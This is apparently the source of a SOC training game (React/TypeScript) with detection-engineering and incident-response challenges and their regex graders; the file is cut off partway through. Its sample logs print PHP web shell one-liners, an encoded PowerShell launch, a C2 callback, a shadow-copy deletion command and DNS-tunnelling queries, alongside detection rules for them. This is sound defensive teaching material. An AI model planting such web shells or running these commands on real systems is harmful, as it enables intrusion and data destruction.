import { useEffect, useMemo, useRef, useState } from "react";
import { useQuery, useQueryClient } from "@tanstack/react-query";
import { api } from "./api";
import { AvatarBadge } from "./rewards";
import { MasterBadge } from "./master-badge";

/* Pro Hackathon: 3-phase SOC loop (browser simulation, simple English).
   Phase 1 detection engineering, Phase 2 broken playbook debugging,
   Phase 3 live attack injection / IR. User writes code/rules in a textarea;
   validators check forgiving token patterns (never execute user code).
   Scoring matrix: True Positives 35% (350), False Positive Reduction 25%
   (250), Speed MTTD/MTTR 25% (250), MITRE + Remediation 15% (150). */

type Cat = "tp" | "fp" | "mitre";
interface Check { label: string; cat: Cat; any?: string[]; absent?: string[] }
interface Challenge {
  phase: 1 | 2 | 3; title: string; glyph: string; story: string;
  logs: string[]; task: string; starter: string; hint: string;
  sample: string; checks: Check[]; alerts?: [number, number]; live?: boolean;
}
const c = (label: string, cat: Cat, ...any: string[]): Check => ({ label, cat, any });
const notC = (label: string, cat: Cat, ...absent: string[]): Check => ({ label, cat, absent });

export const PRO_CHALLENGES: Challenge[] = [
  /* ---------- Phase 1 ---------- */
  { phase: 1, glyph: "📜", title: "Sigma rule: brute force",
    story: "Noisy Windows logs. One outside IP fails login many times, then succeeds. Write a Sigma rule to catch the brute force. Simple words: Sigma = a rule format many SIEM tools can read.",
    logs: ["4625 Failed logon user=admin src=91.240.118.5 (x184)", "4625 Failed logon user=admin src=91.240.118.5", "4624 Success logon user=admin src=91.240.118.5", "4624 Success logon user=priya src=10.0.0.15", "4688 Process created user=SYSTEM svchost.exe"],
    task: "Finish the Sigma rule: failed logons (4625), many in a short time, ignore the normal internal success, add the MITRE tag.",
    starter: "title: Brute force login\nlogsource:\n  product: windows\n  service: security\ndetection:\n  selection:\n    EventID: ___\n  filter:\n    SourceIP: ___\n  condition: ___\n  timeframe: ___\ntags:\n  - attack.___\nlevel: high",
    hint: "EventID 4625 = failed login. Use count() > 10 in 5m. Filter 10.0.0.0/8 internal. MITRE brute force = T1110.",
    sample: "title: Brute force login\nlogsource: {product: windows, service: security}\ndetection:\n  selection: {EventID: 4625}\n  filter: {SourceIP: 10.0.0.0/8}\n  condition: selection and not filter | count() by SourceIP > 10\n  timeframe: 5m\ntags: [attack.credential_access, attack.t1110]",
    checks: [
      c("Catches failed logons (4625)", "tp", "4625"),
      c("Counts many failures (count / threshold > 10)", "tp", "count\\s*\\(", ">\\s*\\d+", "threshold"),
      c("Short time window (5m / 10m)", "tp", "\\b[0-9]+\\s*m\\b", "timeframe\\s*:\\s*[0-9]"),
      c("Groups by source IP or user", "tp", "by\\s+(sourceip|src|ip|user|account)", "group"),
      c("Filters normal internal traffic", "fp", "filter", "not\\s+filter", "10\\.0\\.0"),
      c("MITRE T1110 Brute Force", "mitre", "t1110", "brute.?force"),
    ] },
  { phase: 1, glyph: "🔎", title: "SPL query: Word opens PowerShell",
    story: "Sysmon logs show Word opening PowerShell with a hidden encoded command. Classic phishing malware. Write a Splunk SPL search.",
    logs: ["Sysmon EventCode=1 Image=WINWORD.EXE Parent=explorer.exe", "Sysmon EventCode=1 Image=powershell.exe ParentImage=WINWORD.EXE CommandLine='powershell -enc aQBmAA=='", "Sysmon EventCode=1 Image=notepad.exe Parent=explorer.exe", "Sysmon EventCode=3 Image=powershell.exe DestinationIp=45.155.204.17:4444"],
    task: "Write SPL: Sysmon process creation, PowerShell, encoded command, parent is Word. Count by host. Exclude your IT admin script folder.",
    starter: "index=___ sourcetype=___ EventCode=___\n| where Image LIKE \"%powershell%\" AND CommandLine LIKE \"%___%\"\n| where ParentImage LIKE \"%___%\"\n| stats count by ___, User",
    hint: "index=main sourcetype=Sysmon EventCode=1. Encoded = -enc or -EncodedCommand. Parent = WINWORD.",
    sample: "index=main sourcetype=Sysmon EventCode=1\n| where Image LIKE \"%powershell%\" AND (CommandLine LIKE \"%-enc%\" OR CommandLine LIKE \"%-EncodedCommand%\")\n| where ParentImage LIKE \"%WINWORD%\" AND NOT CommandLine LIKE \"%C:\\\\IT-Admin\\\\%\"\n| stats count by host, User\n| eval mitre=\"T1059.001\"",
    checks: [
      c("Searches Sysmon / process creation", "tp", "sysmon", "eventcode\\s*=\\s*1", "index\\s*="),
      c("Finds PowerShell", "tp", "powershell"),
      c("Finds encoded command (-enc)", "tp", "-enc", "encodedcommand", "frombase64"),
      c("Parent process is Word/Office", "tp", "winword", "parentimage.*office", "parent.*word"),
      c("Counts by host/user", "tp", "stats\\s+count\\s+by", "summarize.*by"),
      c("Excludes IT admin scripts (less noise)", "fp", "not.*it-admin", "exclude", "where\\s+not", "!="),
      c("MITRE T1059.001 PowerShell", "mitre", "t1059", "command and scripting"),
    ] },
  { phase: 1, glyph: "☁️", title: "KQL query: cloud impossible travel",
    story: "JSON cloud sign-in logs: same user logs in from India, then 20 minutes later from another country. Write a Sentinel KQL query.",
    logs: ['{"user":"priya@corp","ip":"49.37.1.2","country":"IN","result":"success","time":"09:00"}', '{"user":"priya@corp","ip":"185.220.14.9","country":"NL","result":"success","time":"09:20"}', '{"user":"priya@corp","ip":"10.8.0.4","country":"IN","result":"success","via":"corp-vpn"}', '{"user":"admin@corp","ip":"185.220.14.9","country":"NL","result":"failure"}'],
    task: "Write KQL on SigninLogs: successful sign-ins, count different countries/IPs per user, alert when 2+ countries. Ignore the company VPN.",
    starter: "SigninLogs\n| where ResultType == ___\n| where IPAddress !contains \"___\"  // corp VPN\n| summarize countries = dcount(___), ips = dcount(IPAddress) by UserPrincipalName, bin(TimeGenerated, 1h)\n| where countries >= ___",
    hint: "ResultType == 0 means success in Sentinel. dcount(Location) or dcount(Country). VPN = 10.8.0.",
    sample: "SigninLogs\n| where ResultType == 0\n| where IPAddress !startswith \"10.8.0.\" // corp VPN\n| summarize countries = dcount(Location), ips = dcount(IPAddress) by UserPrincipalName, bin(TimeGenerated, 1h)\n| where countries >= 2\n// MITRE T1078 Valid Accounts",
    checks: [
      c("Uses SigninLogs", "tp", "signinlogs"),
      c("Only successful sign-ins", "tp", "resulttype\\s*==\\s*0", "result.*success", "status.*success"),
      c("Counts countries/locations per user", "tp", "dcount\\s*\\(\\s*(location|country)", "distinct.*countr"),
      c("Alerts on 2+ countries", "tp", ">=\\s*2", ">\\s*1"),
      c("Ignores company VPN (less noise)", "fp", "10\\.8\\.0", "vpn", "!contains", "!startswith", "not.*vpn"),
      c("MITRE T1078 Valid Accounts", "mitre", "t1078", "valid accounts", "impossible travel"),
    ] },
  { phase: 1, glyph: "🐍", title: "Python parser: web scan in Nginx logs",
    story: "Nginx access log is noisy. One IP asks for many secret pages and gets 404 errors — a scanner. Write a small Python parser. (We only read your code, we never run it.)",
    logs: ['91.240.118.5 - - "GET /.env HTTP/1.1" 404', '91.240.118.5 - - "GET /wp-admin HTTP/1.1" 404', '10.0.0.15 - - "GET /home HTTP/1.1" 200', '91.240.118.5 - - "GET /.git/config HTTP/1.1" 404', '10.0.0.16 - - "GET /logo.png HTTP/1.1" 200'],
    task: "Finish the Python: read lines, pull IP + status with regex, count 404s per IP with Counter, print ALERT when count is high. Ignore internal 10. IPs.",
    starter: "import re\nfrom collections import Counter\ncounts = Counter()\nfor line in open('access.log'):\n    m = re.search(r'___', line)\n    if not m: continue\n    ip, status = m.groups()\n    if status == '___' and not ip.startswith('___'):\n        counts[ip] += 1\nfor ip, n in counts.items():\n    if n > ___:\n        print('ALERT scanner', ip, n)",
    hint: "Regex like r'(\\d+\\.\\d+\\.\\d+\\.\\d+).*\" (\\d{3})'. Status '404'. Internal starts with '10.'.",
    sample: "import re\nfrom collections import Counter\ncounts = Counter()\nfor line in open('access.log'):\n    m = re.search(r'(\\d+\\.\\d+\\.\\d+\\.\\d+).*\" (\\d{3})', line)\n    if not m: continue\n    ip, status = m.groups()\n    if status == '404' and not ip.startswith('10.'):\n        counts[ip] += 1\nfor ip, n in counts.items():\n    if n > 20:\n        print('ALERT scanner', ip, n)  # MITRE T1595 Active Scanning",
    checks: [
      c("Reads log lines", "tp", "for\\s+line\\s+in", "readlines", "open\\s*\\("),
      c("Regex pulls IP address", "tp", "\\\\d\\+\\.\\\\d", "\\[0-9\\]\\+", "ip"),
      c("Counts per IP (Counter/dict)", "tp", "counter", "counts\\[.*\\]\\s*\\+=", "defaultdict"),
      c("Only counts 404 errors", "tp", "404"),
      c("Ignores internal IPs (less noise)", "fp", "startswith\\s*\\(\\s*['\"]10\\.", "not.*10\\.", "internal"),
      c("Prints alert over a threshold", "tp", "alert", "print.*>", "if\\s+n\\s*>"),
      c("MITRE T1595 Active Scanning", "mitre", "t1595", "active scanning", "recon"),
    ] },
  { phase: 1, glyph: "🧬", title: "YARA rule: PHP web shell",
    story: "A strange file upload.php appeared on the web server. Write a YARA-ish rule to find web shells: code that runs commands sent by a visitor.",
    logs: ["upload.php: <?php if(isset($_POST['cmd'])){ system($_POST['cmd']); } ?>", "index.php: <?php echo 'Welcome'; ?>", "shell.php: <?php eval(base64_decode($_REQUEST['x'])); ?>"],
    task: "Write the YARA rule: strings for $_POST/$_REQUEST + system/eval/base64_decode, condition any/all of them, small file size.",
    starter: "rule WebShell_PHP {\n  strings:\n    $a = \"___\"\n    $b = \"___\"\n    $c = \"___\"\n  condition:\n    ___ of ($a, $b, $c) and filesize < ___KB\n}",
    hint: "Danger words: $_POST, $_REQUEST, system(, eval(, base64_decode. Condition: 2 of them.",
    sample: "rule WebShell_PHP {\n  meta: mitre = \"T1505.003 Web Shell\"\n  strings:\n    $a = \"$_POST\"\n    $b = \"system(\"\n    $c = \"eval(base64_decode\"\n  condition:\n    2 of ($a, $b, $c) and filesize < 100KB\n}",
    checks: [
      c("Rule with strings section", "tp", "rule\\s+\\w+", "strings\\s*:"),
      c("Visitor input string ($_POST/$_REQUEST)", "tp", "\\$_post", "\\$_request", "\\$_get"),
      c("Command-run string (system/eval/exec)", "tp", "system\\s*\\(", "eval\\s*\\(", "exec\\s*\\(", "shell_exec"),
      c("Hidden code string (base64_decode)", "tp", "base64_decode", "gzinflate", "str_rot13"),
      c("Condition needs 2+ / any of them", "tp", "of\\s*\\(", "any\\s+of", "all\\s+of"),
      c("File-size limit (less noise)", "fp", "filesize\\s*<"),
      c("MITRE T1505.003 Web Shell", "mitre", "t1505", "web shell"),
    ] },

  /* ---------- Phase 2 ---------- */
  { phase: 2, glyph: "🔕", title: "Noisy SIEM: 500 alerts/minute",
    story: "The SIEM screams 500 alerts/minute. Most are the backup service at 2 AM. Hidden inside: a real credential-dumping attack (mimikatz touching LSASS). Fix the rule: stop the noise, keep the real attack.",
    logs: ["02:00 svc-backup reads files (backup job) x480/min", "02:05 admin opens Task Manager x15/min", "02:07 mimikatz.exe opens lsass.exe memory  <-- REAL ATTACK", "02:10 svc-backup reads files x480/min"],
    task: "Fix the detection: filter svc-backup + backup time window, but ALWAYS alert on mimikatz/LSASS. Condition = selection and not filter.",
    starter: "detection:\n  selection:\n    Image|contains: ['mimikatz', '___']\n  filter_backup:\n    User: ___\n  filter_time:\n    Hour: ___\n  condition: ___",
    hint: "Filter User: svc-backup. Keep lsass. Condition: selection and not filter_backup.",
    sample: "detection:\n  selection:\n    Image|contains: ['mimikatz', 'lsass']\n    TargetImage|contains: 'lsass.exe'\n  filter_backup:\n    User: svc-backup\n  condition: selection and not filter_backup\n# MITRE T1003 OS Credential Dumping. Alerts 500/min -> 1/min (the real one).",
    alerts: [500, 1],
    checks: [
      c("Still catches mimikatz", "tp", "mimikatz"),
      c("Still catches LSASS access", "tp", "lsass"),
      c("Filters backup service account", "fp", "svc-backup", "backup"),
      c("Uses a NOT filter in condition", "fp", "not\\s+filter", "and\\s+not", "exclude"),
      c("MITRE T1003 Credential Dumping", "mitre", "t1003", "credential dumping"),
    ] },
  { phase: 2, glyph: "🐌", title: "Broken regex: log ingestion hangs",
    story: "This regex makes the log pipeline hang (catastrophic backtracking — the pattern tries millions of ways). Fix it so it quickly pulls the IP from failed-login lines.",
    logs: ["Broken: ^(failed\\s+)+login\\s+from\\s+(\\d+\\.)+$", "Line: failed failed failed failed login from 91.240.118.5", "Pipeline: 1 line takes 40 seconds. Queue is full."],
    task: "Write a safe regex: anchor it, capture the full IP in one group, no nested + inside + groups, limit repeats.",
    starter: "pattern = r'^failed login from (___)$'\n# explain in a comment why the old one hung: ___",
    hint: "IP group: (\\d{1,3}(?:\\.\\d{1,3}){3}). No (x+)+ shapes. {1,3} limits repeats.",
    sample: "pattern = r'^failed login from (\\d{1,3}(?:\\.\\d{1,3}){3})$'\n# Old regex had nested quantifiers = catastrophic backtracking (hangs).",
    checks: [
      c("Captures an IP address group", "tp", "\\\\d\\{1,3\\}", "\\\\d\\+\\.\\\\d", "ip"),
      c("Anchored start/end (^ ... $)", "tp", "\\^", "\\$"),
      notC("No nested quantifier (x+)+ left", "fp", "\\([^)]*\\+\\)\\+", "\\(failed"),
      c("Limits repeats ({1,3} / {3})", "fp", "\\{1,3\\}", "\\{3\\}", "\\{1,"),
      c("Explains backtracking in comment", "mitre", "backtrack", "nested", "catastrophic", "hang"),
    ] },
  { phase: 2, glyph: "💥", title: "Broken threat-intel enricher (Python)",
    story: "This Python script checks IPs against a threat feed. It crashes on bad JSON, dies on rate-limit (HTTP 429), and has no timeout. Fix it so it flags bad IPs and never crashes the stream.",
    logs: ["Crash 1: json.decoder.JSONDecodeError on '<html>error</html>'", "Crash 2: HTTP 429 Too Many Requests -> script exits", "Crash 3: feed hangs 10 min, no timeout set", "Goal: flag 185.220.14.9 as malicious, keep going on errors"],
    task: "Fix the script: try/except around JSON, .get() for missing fields, timeout=, on 429 wait (sleep) and retry/backoff, still flag malicious IPs.",
    starter: "import requests, time\ndef check(ip):\n    try:\n        r = requests.get(FEED + ip, timeout=___)\n        if r.status_code == ___:\n            time.sleep(___); return check(ip)  # retry\n        data = r.json()\n        return data.___('malicious', False)\n    except Exception:\n        return ___",
    hint: "timeout=5. 429 = rate limit, sleep then retry. data.get('malicious', False). except: return False.",
    sample: "import requests, time\ndef check(ip, tries=0):\n    try:\n        r = requests.get(FEED + ip, timeout=5)\n        if r.status_code == 429 and tries < 3:\n            time.sleep(2 ** tries)  # backoff\n            return check(ip, tries + 1)\n        data = r.json()\n        return bool(data.get('malicious', False))\n    except Exception:\n        return False  # bad JSON / network: skip, never crash the stream",
    checks: [
      c("try/except so bad JSON cannot crash it", "tp", "try\\s*:", "except"),
      c("Safe field access with .get()", "tp", "\\.get\\s*\\(\\s*['\"]malicious"),
      c("Still flags malicious IPs", "tp", "malicious"),
      c("Timeout on the request", "fp", "timeout\\s*=\\s*\\d"),
      c("Handles 429 rate limit", "fp", "429"),
      c("Waits / backs off before retry", "fp", "sleep\\s*\\(\\s*[\\d2]", "backoff"),
    ] },
  { phase: 2, glyph: "🌊", title: "Overly broad rule floods the queue",
    story: "Someone wrote index=* user=* — every log alerts. 10,000 alerts/day, analysts ignore all of them. Rewrite it tight: only failed logons, only many, no service accounts.",
    logs: ["Old rule: index=* user=*  -> 10,000 alerts/day", "Real attack inside: 912 failed logons for admin from 185.220.14.9", "Noise: svc-print, svc-backup normal logons all day"],
    task: "Rewrite the SPL: right index + EventCode 4625, count by user+src, threshold, exclude svc-* service accounts.",
    starter: "index=___ EventCode=___\n| where NOT match(User, \"^svc-\")\n| stats count by User, src_ip\n| where count > ___",
    hint: "index=windows EventCode=4625. Threshold count > 20. Exclude svc- accounts.",
    sample: "index=windows sourcetype=WinEventLog:Security EventCode=4625\n| where NOT match(User, \"^svc-\")\n| stats count by User, src_ip\n| where count > 20\n// MITRE T1110. Alerts 10000/day -> ~2/day.",
    alerts: [10000, 2],
    checks: [
      c("Narrow index (not index=*)", "tp", "index\\s*=\\s*(windows|main|security|wineventlog)"),
      notC("No index=* / user=* left", "fp", "index\\s*=\\s*\\*", "user\\s*=\\s*\\*"),
      c("Only failed logons (4625)", "tp", "4625"),
      c("Counts by user / source IP", "tp", "stats\\s+count\\s+by"),
      c("Threshold so one typo does not alert", "fp", "count\\s*>\\s*\\d+", "where\\s+count"),
      c("Excludes service accounts", "fp", "svc-", "service account", "not.*svc"),
      c("MITRE T1110 Brute Force", "mitre", "t1110", "brute.?force"),
    ] },

  /* ---------- Phase 3 ---------- */
  { phase: 3, glyph: "🚨", title: "Live attack: brute force → lateral movement",
    story: "LIVE FEED. Events arrive one by one. Reveal them, find the attack chain, map MITRE, write containment. Timer is running — MTTR matters.",
    logs: ["02:10 4625 x640 failed logon admin from 185.220.14.9", "02:14 4624 SUCCESS admin from 185.220.14.9", "02:16 4720 new user 'support2' created, added to Administrators", "02:19 SMB login PC-FINANCE-04 as support2 from WS-ADMIN-01 (lateral movement)", "02:22 PsExec service installed on PC-FINANCE-04"],
    task: "Write: 1) attack chain in order 2) MITRE IDs 3) containment commands (disable account, block IP, isolate host) 4) short report.",
    starter: "Attack chain: ___ -> ___ -> ___\nMITRE: T1110, ___, ___\nContainment:\n  Disable-ADAccount -Identity ___\n  New-NetFirewallRule -RemoteAddress ___ -Action Block\n  Isolate host: ___\nReport: summary=___ impact=___ next=___",
    hint: "Chain: brute force → valid account → new admin user → lateral movement (SMB/PsExec). MITRE: T1110, T1078, T1136, T1021.002.",
    sample: "Attack chain: brute force admin -> success login -> new admin user support2 -> SMB lateral movement to PC-FINANCE-04 -> PsExec\nMITRE: T1110 Brute Force, T1078 Valid Accounts, T1136 Create Account, T1021.002 SMB/Windows Admin Shares\nContainment:\n  Disable-ADAccount -Identity support2; Disable-ADAccount -Identity admin\n  New-NetFirewallRule -DisplayName BlockAttacker -RemoteAddress 185.220.14.9 -Action Block\n  Isolate PC-FINANCE-04 and WS-ADMIN-01 from network (EDR isolate)\nReport: summary=external brute force became domain admin; impact=finance PC reached, no data theft seen yet; next=hunt support2 logons, reset admin password, enable MFA/lockout",
    live: true,
    checks: [
      c("Chain starts with brute force", "tp", "brute"),
      c("Spots new admin account support2", "tp", "support2", "new (admin )?user", "4720"),
      c("Spots lateral movement / SMB / PsExec", "tp", "lateral", "smb", "psexec"),
      c("MITRE T1110 + T1078/T1136/T1021", "mitre", "t1021", "t1136", "t1078"),
      c("Disables the bad account", "mitre", "disable-adaccount", "disable.*account", "net user.*\\/active:no"),
      c("Blocks attacker IP in firewall", "mitre", "185\\.220\\.14\\.9", "firewall.*block", "block.*ip"),
      c("Isolates the host", "mitre", "isolate", "quarantine", "disconnect.*host"),
      c("Report has summary/impact", "fp", "summary", "impact"),
    ] },
  { phase: 3, glyph: "🕳️", title: "Live attack: DNS tunnelling exfiltration",
    story: "LIVE FEED. One PC sends hundreds of long, strange DNS questions. Data is hiding inside the names. Stop the leak.",
    logs: ["10:01 DNS TXT query aGVsbG8td29ybGQ.evil-c2.example from PC-DEV-11", "10:05 214 long-subdomain queries/hour, all to evil-c2.example", "10:09 PC-DEV-11 reads C:\\Finance\\salaries.xlsx", "10:12 DNS answers carry small commands back (TXT records)"],
    task: "Write: 1) what is happening 2) MITRE IDs 3) containment (block domain, isolate PC, hunt) 4) report. Decode hint: aGVsbG8 = 'hello' in base64.",
    starter: "Attack: data hidden in ___ queries to ___\nMITRE: T1071.004, ___\nContainment:\n  Block domain ___ at DNS/firewall\n  Isolate ___\n  Hunt: search DNS logs for ___\nReport: summary=___ impact=___ next=___",
    hint: "DNS tunnelling = T1071.004 DNS + T1048 Exfiltration. Block evil-c2.example, isolate PC-DEV-11.",
    sample: "Attack: data hidden in DNS TXT queries (base64 subdomains) to evil-c2.example from PC-DEV-11\nMITRE: T1071.004 DNS, T1048 Exfiltration Over Alternative Protocol, T1005 Data from Local System\nContainment:\n  Block domain evil-c2.example at DNS sinkhole + firewall\n  Isolate PC-DEV-11 (EDR isolate), keep it powered for forensics\n  Hunt: search all DNS logs for evil-c2.example and long TXT queries\nReport: summary=DNS tunnelling exfiltration; impact=salaries.xlsx may have leaked; next=check what was sent, reset user password, block new/unknown TLDs",
    live: true,
    checks: [
      c("Names DNS tunnelling / data in DNS", "tp", "dns tunnel", "tunnell?ing", "data.*dns", "hidden in dns"),
      c("Spots base64 / encoded subdomains", "tp", "base64", "encoded", "subdomain"),
      c("Names the bad domain / PC", "tp", "evil-c2", "pc-dev-11"),
      c("MITRE T1071.004 DNS", "mitre", "t1071", "application layer protocol.*dns"),
      c("MITRE exfiltration T1048/T1567", "mitre", "t1048", "t1567", "exfiltration"),
      c("Blocks the domain", "mitre", "block.*domain", "sinkhole", "block.*evil-c2"),
      c("Isolates the PC", "mitre", "isolate", "quarantine"),
      c("Hunts other PCs / report impact", "fp", "hunt", "search.*dns logs", "impact"),
    ] },
  { phase: 3, glyph: "🔐", title: "Live attack: ransomware + C2 callback",
    story: "LIVE FEED. PowerShell runs a base64 blob, calls a C2 server, then files start encrypting. Contain fast — every minute more files die.",
    logs: ["11:30 WINWORD -> powershell -enc SQBuAHYAbwBrAGUA... (base64)", "11:31 powershell connects 45.155.204.17:4444 (C2 callback)", "11:33 vssadmin delete shadows /all (deletes backups!)", "11:35 Files renamed .locked, ransom note README.txt appears", "11:36 Same C2 IP seen from PC-HR-02"],
    task: "Write: 1) attack chain 2) MITRE IDs 3) containment script (isolate host, block C2 IP, disable user, protect backups) 4) incident report.",
    starter: "Attack chain: phishing Word -> ___ -> C2 ___ -> ___\nMITRE: T1059.001, T1071.001, ___\nContainment script:\n  Disable-NetAdapter / EDR isolate ___\n  Block IP ___ in firewall\n  Disable user ___\n  Protect backups: ___\nReport: summary=___ impact=___ next=___",
    hint: "Ransomware = T1486 Data Encrypted for Impact. Shadow-copy delete = T1490. Isolate first, do NOT power off (evidence in memory).",
    sample: "Attack chain: phishing Word -> encoded PowerShell -> C2 45.155.204.17:4444 -> shadow copies deleted -> ransomware encrypts files\nMITRE: T1059.001 PowerShell, T1071.001 Web Protocols C2, T1490 Inhibit System Recovery, T1486 Data Encrypted for Impact\nContainment script:\n  EDR isolate host + Disable-NetAdapter (keep power ON for memory evidence)\n  Block IP 45.155.204.17 in firewall, hunt PC-HR-02 too\n  Disable the user account, force password reset\n  Protect backups: disconnect backup server, verify offline copies\nReport: summary=ransomware via phishing; impact=files .locked on 1-2 PCs; next=restore from clean backup, hunt C2 IP everywhere, user awareness training",
    live: true,
    checks: [
      c("Chain: phishing/Word → PowerShell", "tp", "phishing", "winword", "word.*powershell"),
      c("Spots base64 encoded PowerShell", "tp", "base64", "-enc", "encoded"),
      c("Spots C2 callback IP/port", "tp", "45\\.155\\.204\\.17", "c2", "4444"),
      c("Spots shadow-copy deletion / encryption", "tp", "shadow", "vssadmin", "encrypt", "ransom"),
      c("MITRE T1486 ransomware", "mitre", "t1486", "data encrypted"),
      c("MITRE T1059.001 / T1071 C2", "mitre", "t1059", "t1071"),
      c("Isolates host (keeps evidence)", "mitre", "isolate", "disable-netadapter", "quarantine"),
      c("Blocks C2 + protects backups", "fp", "block.*45\\.155", "backup", "block.*ip"),
    ] },
];

const MAX: Record<Cat, number> = { tp: 350, fp: 250, mitre: 150 };
const SPEED_MAX = 250;
const gradeOf = (s: number) => (s >= 900 ? "S" : s >= 750 ? "A" : s >= 600 ? "B" : "C");
const fmt = (s: number) => `${Math.floor(Math.abs(s) / 3600)}:${String(Math.floor(Math.abs(s) / 60) % 60).padStart(2, "0")}:${String(Math.abs(s) % 60).padStart(2, "0")}`;

function runChecks(ch: Challenge, text: string): boolean[] {
  return ch.checks.map((k) => {
    if (k.absent) return !k.absent.some((p) => new RegExp(p, "i").test(text));
    return (k.any ?? []).some((p) => new RegExp(p, "i").test(text));
  });
}
/* Points per check, normalised so each category totals its matrix max. */
const checkPoints = PRO_CHALLENGES.map((ch) => ch.checks.map((k) => {
  const total = PRO_CHALLENGES.reduce((n, x) => n + x.checks.filter((y) => y.cat === k.cat).length, 0);
  return MAX[k.cat] / total;
}));

interface Locked { earned: Record<Cat, number>; passed: number; total: number; tries: number }

export function ProHackathonTab(props: { token: string; name: string; onNotice: (m: string) => void; onChanged: () => void }) {
  const queryClient = useQueryClient();
  const q = useQuery({ queryKey: ["proHackathon", props.token], queryFn: () => api.getProHackathon({ token: props.token }) });
  const [screen, setScreen] = useState<"home" | "play" | "result">("home");
  const [duration, setDuration] = useState<45 | 120 | 240>(45);
  const [idx, setIdx] = useState(0);
  const [text, setText] = useState("");
  const [tries, setTries] = useState(0);
  const [checked, setChecked] = useState<boolean[] | null>(null);
  const [showHint, setShowHint] = useState(false);
  const [showSample, setShowSample] = useState(false);
  const [revealed, setRevealed] = useState(2);
  const [locked, setLocked] = useState<Locked[]>([]);
  const [elapsed, setElapsed] = useState(0);
  const [paused, setPaused] = useState(false);
  const [result, setResult] = useState<{ grade: string; xpAwarded: number; myRank: number; totalPlayers: number; bestScore: number; firstCompletion: boolean } | null>(null);
  const submittedRef = useRef(false);

  useEffect(() => {
    if (screen !== "play" || paused) return;
    const t = window.setInterval(() => setElapsed((e) => e + 1), 1000);
    return () => window.clearInterval(t);
  }, [screen, paused]);

  const ch = PRO_CHALLENGES[idx];
  const earned = useMemo(() => {
    const e: Record<Cat, number> = { tp: 0, fp: 0, mitre: 0 };
    for (const l of locked) { e.tp += l.earned.tp; e.fp += l.earned.fp; e.mitre += l.earned.mitre; }
    return e;
  }, [locked]);
  const extraTries = locked.reduce((n, l) => n + Math.max(0, l.tries - 1), 0) + Math.max(0, tries - 1);
  const speedScore = useMemo(() => {
    const ratio = elapsed / Math.max(1, duration * 60);
    const base = ratio <= 1 ? 1 - 0.5 * ratio : Math.max(0, 0.5 - (ratio - 1));
    return Math.round(SPEED_MAX * base * Math.max(0.7, 1 - extraTries * 0.02));
  }, [elapsed, duration, extraTries]);
  const liveTotal = Math.round(earned.tp + earned.fp + earned.mitre) + speedScore;

  const start = () => {
    setIdx(0); setLocked([]); setElapsed(0); setPaused(false); setResult(null);
    submittedRef.current = false; openChallenge(0); setScreen("play");
    window.scrollTo({ top: 0 });
  };
  const openChallenge = (i: number) => {
    setText(PRO_CHALLENGES[i]?.starter ?? ""); setTries(0); setChecked(null);
    setShowHint(false); setShowSample(false); setRevealed(2);
  };
  const check = () => {
    if (!ch || paused) return;
    setChecked(runChecks(ch, text)); setTries((t) => t + 1);
  };
  const passedCount = checked?.filter(Boolean).length ?? 0;
  const canContinue = checked !== null && ch !== undefined && (passedCount / ch.checks.length >= 0.6 || tries >= 3);

  const lockAndNext = (skip: boolean) => {
    if (!ch) return;
    const res = skip || !checked ? ch.checks.map(() => false) : checked;
    const e: Record<Cat, number> = { tp: 0, fp: 0, mitre: 0 };
    res.forEach((ok, i) => { const k = ch.checks[i]; if (ok && k) e[k.cat] += checkPoints[idx]?.[i] ?? 0; });
    const nextLocked = [...locked, { earned: e, passed: res.filter(Boolean).length, total: ch.checks.length, tries: Math.max(1, tries) }];
    setLocked(nextLocked);
    if (idx + 1 >= PRO_CHALLENGES.length) { void finish(nextLocked); return; }
    setIdx(idx + 1); openChallenge(idx + 1); window.scrollTo({ top: 0 });
  };

  const finish = async (all: Locked[]) => {
    if (submittedRef.current) return;
    submittedRef.current = true;
    const e: Record<Cat, number> = { tp: 0, fp: 0, mitre: 0 };
    for (const l of all) { e.tp += l.earned.tp; e.fp += l.earned.fp; e.mitre += l.earned.mitre; }
    const extra = all.reduce((n, l) => n + Math.max(0, l.tries - 1), 0);
    const ratio = elapsed / Math.max(1, duration * 60);
    const base = ratio <= 1 ? 1 - 0.5 * ratio : Math.max(0, 0.5 - (ratio - 1));
    const speed = Math.round(SPEED_MAX * base * Math.max(0.7, 1 - extra * 0.02));
    const total = Math.min(1000, Math.round(e.tp + e.fp + e.mitre) + speed);
    setScreen("result");
    try {
      const res = await api.submitProHackathon({ token: props.token, score: total, timeSeconds: elapsed, durationMinutes: duration });
      setResult(res);
      if (res.xpAwarded > 0) props.onNotice(`🏆 Pro Hackathon finished! Grade ${res.grade} · +${res.xpAwarded} XP · Rank #${res.myRank}`);
      await queryClient.invalidateQueries({ queryKey: ["proHackathon"] });
      props.onChanged();
    } catch (err) {
      props.onNotice(err instanceof Error ? err.message : "Could not save Pro Hackathon result.");
    }
  };

  const bars = (e: Record<Cat, number>, speed: number) => (
    <div className="grid gap-2 text-sm">
      {([["🎯 True Positive Accuracy (35%)", e.tp, MAX.tp, "bg-emerald-400"],
         ["🔕 False Positive Reduction (25%)", e.fp, MAX.fp, "bg-cyan-400"],
         ["⚡ Speed MTTD/MTTR (25%)", speed, SPEED_MAX, "bg-amber-400"],
         ["🗺️ MITRE + Remediation (15%)", e.mitre, MAX.mitre, "bg-fuchsia-400"]] as const).map(([label, val, max, color]) => (
        <div key={label}>
          <div className="flex justify-between"><span>{label}</span><b>{Math.round(val)}/{max}</b></div>
          <div className="mt-1 h-2.5 overflow-hidden rounded-full bg-white/15">
            <div className={`h-full ${color} transition-all`} style={{ width: `${Math.min(100, (val / max) * 100)}%` }} />
          </div>
        </div>
      ))}
    </div>
  );

  const board = q.data?.leaderboard ?? [];
  const boardList = (
    <div className="mt-4 rounded-3xl bg-[var(--surface)] p-5 ring-1 ring-[var(--border)]">
      <h3 className="font-bold">🏆 Pro Hackathon leaderboard (all-time best)</h3>
      {board.length === 0
        ? <p className="mt-2 text-sm text-[var(--dim)]">No Pro scores yet. Finish the 3 phases and take rank #1!</p>
        : <ol className="mt-3 space-y-2">{board.map((r) => (
            <li key={r.rank} className={`flex items-center gap-3 rounded-2xl px-3 py-2 ${r.isMe ? "bg-[var(--surface-2)] ring-1 ring-[var(--accent)]" : ""}`}>
              <span className="w-8 font-black">{r.rank === 1 ? "🥇" : r.rank === 2 ? "🥈" : r.rank === 3 ? "🥉" : `#${r.rank}`}</span>
              <AvatarBadge avatarId={r.avatarId} avatarFrame={r.avatarFrame} size={32} name={r.name} />
              <span className="flex min-w-0 flex-1 items-center gap-2">
